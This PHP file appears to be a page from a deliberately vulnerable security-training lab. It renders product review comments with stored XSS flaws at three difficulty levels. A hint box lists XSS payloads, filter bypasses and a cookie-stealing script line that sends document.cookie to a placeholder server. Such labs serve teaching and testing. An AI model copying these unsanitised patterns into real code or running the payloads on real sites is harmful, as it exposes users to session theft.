<?php
/**
 * PRODUCT REVIEWS PAGE
 * VULNERABILITY: Stored XSS - Review comments rendered without sanitization
 */
require_once __DIR__ . '/../config.php';

$difficulty = getDifficulty();
$error = '';
$success = '';

$product_id = intval($_GET['id'] ?? 1);

// Get product info
$stmt = $conn->prepare("SELECT * FROM products WHERE id = ?");
$stmt->bind_param("i", $product_id);
$stmt->execute();
$product = $stmt->get_result()->fetch_assoc();
$stmt->close();

if (!$product) {
    redirect('/products/list.php', 'Product not found.', 'error');
}

// Handle review submission
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isLoggedIn()) {
    $rating = intval($_POST['rating'] ?? 5);
    $comment = $_POST['comment'] ?? '';
    
    // Log the payload
    logPayload('xss', '/products/reviews.php', "comment=" . $comment);
    
    if (empty($comment)) {
        $error = 'Please enter a comment.';
    } else {
        $stmt = $conn->prepare("INSERT INTO reviews (product_id, user_id, rating, comment) VALUES (?, ?, ?, ?)");
        $userId = getCurrentUserId();
        $stmt->bind_param("iiis", $product_id, $userId, $rating, $comment);
        
        if ($stmt->execute()) {
            $success = 'Review submitted successfully!';
        } else {
            $error = 'Failed to submit review: ' . $stmt->error;
        }
        $stmt->close();
    }
}

// Get reviews
$query = "SELECT r.*, u.username FROM reviews r JOIN users u ON r.user_id = u.id WHERE r.product_id = $product_id ORDER BY r.created_at DESC";
$reviews = $conn->query($query);

$pageTitle = $product['name'] . ' - Reviews';
require_once __DIR__ . '/../includes/header.php';
?>

<div class="page-header">
    <a href="/products/list.php" style="color: var(--text-muted); text-decoration: none;">← Back to Products</a>
    <h1 class="page-title" style="margin-top: var(--space-md);"><?= htmlspecialchars($product['name']) ?></h1>
    <p class="page-subtitle"><?= htmlspecialchars($product['description']) ?></p>
    <p style="margin-top: var(--space-sm);">
        <strong style="color: var(--accent-primary);">$<?= number_format($product['price'], 2) ?></strong>
        <span style="color: var(--text-muted);"> | Stock: <?= $product['stock'] ?></span>
    </p>
</div>

<div class="grid grid-2">
    <div>
        <h2 style="margin-bottom: var(--space-lg);">📝 Customer Reviews</h2>
        
        <?php if ($reviews->num_rows > 0): ?>
            <?php while ($review = $reviews->fetch_assoc()): ?>
                <div class="review-card">
                    <div class="review-header">
                        <span class="review-author"><?= htmlspecialchars($review['username']) ?></span>
                        <span class="review-rating">
                            <?= str_repeat('⭐', $review['rating']) ?>
                        </span>
                    </div>
                    <div class="review-content">
                        <?php
                        // VULNERABLE: Review content rendered based on difficulty
                        if ($difficulty === 'easy') {
                            // No sanitization at all - direct XSS
                            echo $review['comment'];
                        } elseif ($difficulty === 'medium') {
                            // Basic filter - blocks <script> but bypassable
                            $filtered = preg_replace('/<script\b[^>]*>(.*?)<\/script>/is', '[BLOCKED]', $review['comment']);
                            echo $filtered;
                        } else {
                            // HTML entity encoding but innerHTML still vulnerable
                            echo '<span class="review-text" data-content="' . $review['comment'] . '">';
                            echo htmlspecialchars($review['comment']);
                            echo '</span>';
                        }
                        ?>
                    </div>
                    <small style="color: var(--text-muted);"><?= $review['created_at'] ?></small>
                </div>
            <?php endwhile; ?>
        <?php else: ?>
            <p style="color: var(--text-muted);">No reviews yet. Be the first to review!</p>
        <?php endif; ?>
    </div>
    
    <div>
        <div class="card">
            <h3 style="margin-bottom: var(--space-lg);">Write a Review</h3>
            
            <?php if (!isLoggedIn()): ?>
                <div class="alert alert-warning">
                    <a href="/auth/login.php">Login</a> to write a review.
                </div>
            <?php else: ?>
                <?php if ($error): ?>
                    <div class="alert alert-danger"><?= $error ?></div>
                <?php endif; ?>
                
                <?php if ($success): ?>
                    <div class="alert alert-success"><?= $success ?></div>
                <?php endif; ?>
                
                <form method="POST">
                    <div class="form-group">
                        <label class="form-label">Rating</label>
                        <select name="rating" class="form-control">
                            <option value="5">⭐⭐⭐⭐⭐ Excellent</option>
                            <option value="4">⭐⭐⭐⭐ Good</option>
                            <option value="3">⭐⭐⭐ Average</option>
                            <option value="2">⭐⭐ Poor</option>
                            <option value="1">⭐ Terrible</option>
                        </select>
                    </div>
                    
                    <div class="form-group">
                        <label class="form-label">Your Review</label>
                        <textarea name="comment" class="form-control" rows="4" placeholder="Share your experience with this product..."></textarea>
                    </div>
                    
                    <button type="submit" class="btn btn-primary">Submit Review</button>
                </form>
            <?php endif; ?>
        </div>
        
        <div class="hint-box" style="margin-top: var(--space-lg);">
            <div class="hint-title">🎯 XSS Attack Lab</div>
            <div class="hint-content">
                <p><strong>Vulnerability:</strong> Stored Cross-Site Scripting</p>
                <p><strong>Difficulty:</strong> <?= strtoupper($difficulty) ?></p>
                <hr style="margin: 10px 0; border-color: var(--border-color);">
                
                <?php if ($difficulty === 'easy'): ?>
                    <p>✅ No input sanitization</p>
                    <p><strong>Try:</strong></p>
                    <code>&lt;script&gt;alert('XSS')&lt;/script&gt;</code>
                    <br><br>
                    <code>&lt;img src=x onerror=alert('XSS')&gt;</code>
                    
                <?php elseif ($difficulty === 'medium'): ?>
                    <p>⚠️ &lt;script&gt; tags are filtered</p>
                    <p><strong>Bypasses to try:</strong></p>
                    <ul>
                        <li><code>&lt;img src=x onerror=alert(1)&gt;</code></li>
                        <li><code>&lt;svg onload=alert(1)&gt;</code></li>
                        <li><code>&lt;body onload=alert(1)&gt;</code></li>
                        <li><code>&lt;ScRiPt&gt;alert(1)&lt;/ScRiPt&gt;</code></li>
                    </ul>
                    
                <?php else: ?>
                    <p>⚠️ HTML entities encoded</p>
                    <p><strong>Hint:</strong> Check the data-content attribute in the HTML source.</p>
                    <p>The content is stored in an attribute - can you break out?</p>
                    <code>" onclick="alert(1)" x="</code>
                <?php endif; ?>
                
                <hr style="margin: 10px 0; border-color: var(--border-color);">
                <p><strong>Cookie Stealer:</strong></p>
                <code style="font-size: 0.75rem;">&lt;script&gt;new Image().src='http://YOUR_SERVER/steal?c='+document.cookie&lt;/script&gt;</code>
            </div>
        </div>
    </div>
</div>

<?php require_once __DIR__ . '/../includes/footer.php'; ?>
